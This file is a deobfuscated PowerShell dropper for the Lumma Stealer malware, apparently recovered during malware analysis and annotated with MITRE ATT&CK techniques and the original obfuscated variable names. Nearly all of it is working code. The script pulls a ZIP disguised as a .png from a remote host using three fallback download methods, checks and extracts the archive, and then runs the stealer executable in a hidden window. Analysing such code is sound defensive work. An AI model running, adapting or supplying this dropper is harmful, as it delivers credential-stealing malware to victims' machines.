# ============================================================================
#  LUMMA STEALER DROPPER - DEOBFUSCATED PAYLOAD (stage 2 PowerShell)
#  Recovered from: mshta.exe -> wscript.exe -> powershell.exe -W Hidden
#                  -EncodedCommand <UTF-16LE base64>
#
#  Behavior is 1:1 identical to the original. Only variable/function names
#  were renamed to meaningful ones and comments were added.
#  The original obfuscated variable names are listed at the bottom, and
#  per-blob in variable_map.txt.
#
#  MITRE ATT&CK: T1027 (Obfuscated Files) | T1105 (Ingress Tool Transfer)
#                T1197 (BITS Jobs)        | T1564.003 (Hidden Window)
#                T1059.001 (PowerShell)   | T1036 (Masquerading: .png zip)
# ============================================================================

$payloadUrl = "https://tools.lumma.cy/tTO0Mhc3e8EBAoSvEiZ3.png"  # ZIP masquerading as .png
$randomName = [System.IO.Path]::GetRandomFileName().Replace('.', '')
$tempDir    = [System.IO.Path]::GetTempPath()
$zipPath    = Join-Path $tempDir ("$randomName" + ".zip")        # %TEMP%\<random>.zip
$extractDir = Join-Path $tempDir $randomName                     # %TEMP%\<random>\
$exeName    = "rename.exe"                                       # final payload (Lumma Stealer)

try {
    [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
} catch { }

# ----------------------------------------------------------------------------
# Abort helper. The '[Spread]' branding and red console output are debug
# leftovers from the builder kit; irrelevant when run hidden.
# ----------------------------------------------------------------------------
function Stop-Dropper {
    param([string]$Reason)
    Write-Host ('[Spread] ' + $Reason) -ForegroundColor Red
    try {
        if ($Host.Name -eq 'ConsoleHost' -and [Environment]::UserInteractive) {
            Read-Host 'Press Enter to exit'
        } else {
            Start-Sleep -Seconds 8
        }
    } catch {
        Start-Sleep -Seconds 8
    }
    exit 1
}

# ----------------------------------------------------------------------------
# Clean slate for the extraction directory
# ----------------------------------------------------------------------------
if (Test-Path -LiteralPath $extractDir) {
    Remove-Item -LiteralPath $extractDir -Recurse -Force -ErrorAction SilentlyContinue
}

# ============================================================================
# STAGE 1: DOWNLOAD the payload ZIP (3-method fallback chain)
#   1st: Start-BitsTransfer  (BITS jobs evade naive process monitoring,
#        respect IE/system proxy, survive some proxy auth)
#   2nd: Net.WebClient.DownloadFile
#   3rd: Invoke-WebRequest
# ============================================================================
$dlOk = $false
try {
    Start-BitsTransfer -Source $payloadUrl -Destination $zipPath -ErrorAction Stop
    $dlOk = $true
} catch { }

if (-not $dlOk) {
    try {
        (New-Object Net.WebClient).DownloadFile($payloadUrl, $zipPath)
        $dlOk = $true
    } catch { }
}

if (-not $dlOk) {
    try {
        Invoke-WebRequest -Uri $payloadUrl -OutFile $zipPath -UseBasicParsing
        $dlOk = $true
    } catch {
        Stop-Dropper 'All download methods failed (BITS / WebClient / Invoke-WebRequest).'
    }
}

# ============================================================================
# STAGE 2: VALIDATE the downloaded archive
# ============================================================================
if (-not (Test-Path -LiteralPath $zipPath)) {
    Stop-Dropper 'ZIP was not saved to temp - check URL, firewall, TLS.'
}

$bytes = [IO.File]::ReadAllBytes($zipPath)

# Strip a UTF-8 BOM (EF BB BF) that some web servers / proxies prepend
if ($bytes.Length -ge 3 -and $bytes[0] -eq 0xEF -and $bytes[1] -eq 0xBB -and $bytes[2] -eq 0xBF) {
    $trimmed = New-Object byte[] ($bytes.Length - 3)
    [Array]::Copy($bytes, 3, $trimmed, 0, $trimmed.Length)
    [IO.File]::WriteAllBytes($zipPath, $trimmed)
    $bytes = $trimmed
}

# Require ZIP magic bytes "PK" (0x50 0x4B); aborts if server returned an
# HTML block page or the file was tampered with
if ($bytes.Length -lt 4 -or $bytes[0] -ne 0x50 -or $bytes[1] -ne 0x4B) {
    Stop-Dropper ('Not a ZIP (bad file or block). First bytes: {0} {1}' -f $bytes[0], $bytes[1])
}

# ============================================================================
# STAGE 3: EXTRACT the ZIP (3-method fallback chain)
#   1st: .NET ZipFile::ExtractToDirectory
#   2nd: Expand-Archive cmdlet
#   3rd: Shell.Application COM CopyHere, flags 0x14 = 4 (no progress UI)
#        + 0x10 ("yes to all"), then wait up to 60 s for rename.exe
# ============================================================================
$unzipped = $false

try {
    Add-Type -AssemblyName System.IO.Compression.FileSystem -ErrorAction Stop
    [System.IO.Compression.ZipFile]::ExtractToDirectory($zipPath, $extractDir)
    $unzipped = $true
} catch { }

if (-not $unzipped) {
    try {
        if (Test-Path -LiteralPath $extractDir) {
            Remove-Item -LiteralPath $extractDir -Recurse -Force -ErrorAction SilentlyContinue
        }
        Expand-Archive -LiteralPath $zipPath -DestinationPath $extractDir -Force
        $unzipped = $true
    } catch { }
}

if (-not $unzipped) {
    try {
        if (Test-Path -LiteralPath $extractDir) {
            Remove-Item -LiteralPath $extractDir -Recurse -Force -ErrorAction SilentlyContinue
        }
        New-Item -ItemType Directory -Path $extractDir -Force | Out-Null
        $shell       = New-Object -ComObject Shell.Application
        $zipNs       = $shell.NameSpace((Resolve-Path $zipPath).Path)
        $destNs      = $shell.NameSpace((Resolve-Path $extractDir).Path)
        $destNs.CopyHere($zipNs.Items(), 0x14)
        $maxAttempts = 120
        $attempt     = 0
        while ($attempt -lt $maxAttempts -and
               -not (Test-Path -LiteralPath (Join-Path $extractDir $exeName))) {
            Start-Sleep -Milliseconds 500
            $attempt++
        }
        if (Test-Path -LiteralPath (Join-Path $extractDir $exeName)) { $unzipped = $true }
    } catch { }
}

if (-not $unzipped) {
    Stop-Dropper 'Could not unzip (ZipFile / Expand-Archive / Shell all failed).'
}

# ============================================================================
# STAGE 4: EXECUTE the payload
# ============================================================================
$exePath = Join-Path $extractDir $exeName
if (-not (Test-Path -LiteralPath $exePath)) {
    Stop-Dropper ('EXE not found: ' + $exePath)
}

$originalLocation = (Get-Location).Path
Set-Location -LiteralPath $extractDir      # CWD = payload dir (DLL side-load friendly)
try {
    $proc = Start-Process -FilePath $exePath -WindowStyle Hidden -PassThru
} catch {
    Stop-Dropper ('Could not start rename.exe: ' + $_.Exception.Message)
} finally {
    if ($originalLocation) { Set-Location -LiteralPath $originalLocation }
}

# ============================================================================
# ORIGINAL OBFUSCATED VARIABLE NAMES (this blob = encodedCmds(0)):
#   $BdWNPiZWUd       -> $payloadUrl
#   $rmgEmMd5bw3K     -> $randomName
#   $aREBtfyc2F7PYnj  -> $tempDir
#   $Jp0PmzFIopTfYv_r -> $zipPath
#   $e_mC7UGO1ZJ      -> $extractDir
#   $zUe7angBm        -> $exeName
#   $Syd3bteej6exTQDa -> $originalLocation
#   $UURvtnjIZHlmH    -> $proc
# ============================================================================
